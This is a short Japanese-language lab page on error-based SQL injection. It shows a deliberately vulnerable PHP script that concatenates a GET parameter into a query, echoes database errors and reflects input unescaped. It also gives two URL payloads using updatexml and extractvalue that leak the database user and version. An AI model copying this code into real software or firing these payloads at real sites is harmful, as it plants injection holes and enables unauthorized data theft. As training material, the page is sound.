## SQLインジェクション-02

エラーベースのSQLインジェクション

## 脆弱なソースコード (PHP) 

```
<?php
function connectDB(){
    $dbserver = "mysql:host=mysql; dbname=vuln; charset=utf8";
    $dbusername = "root";
    $dbpassword = "root";
    try {
        $GLOBALS['pdo'] = new PDO($dbserver, $dbusername, $dbpassword);
        $GLOBALS['pdo']->setAttribute(PDO::ATTR_ERRMODE,PDO::ERRMODE_EXCEPTION);
    } catch (PDOException $e) {
        $msg = $e->getMessage();
    }
}
if(isset($_GET['id'])){
    connectDB();
    $id = filter_input(INPUT_GET,"id");
    try {
        $sql = "SELECT * FROM users where id =".$id." limit 1";
        $stmt = $pdo->prepare($sql);
        $stmt->execute();
	    $user = $stmt->fetch();
        if($user['id']){
            echo "<div class=\"main\">id ". $id ." is exist</div>";
        }else{
            echo "<div class=\"main\">id ". $id ." is not exist</div>";
        }
    } catch (PDOException $e) {
        $msg = $e->getMessage();
        echo $msg;
    }
}else {
    echo "usage: ?id=1";
    echo "<br>";
    highlight_file(__FILE__);
}
?>
```

## 攻撃方法

`sqli-02.php?id=1%20and%20updatexml(1,concat(0x3a,user()),1)`

`sqli-02.php?id=1%20and%20extractvalue(1,concat(%27/%27,version()));`

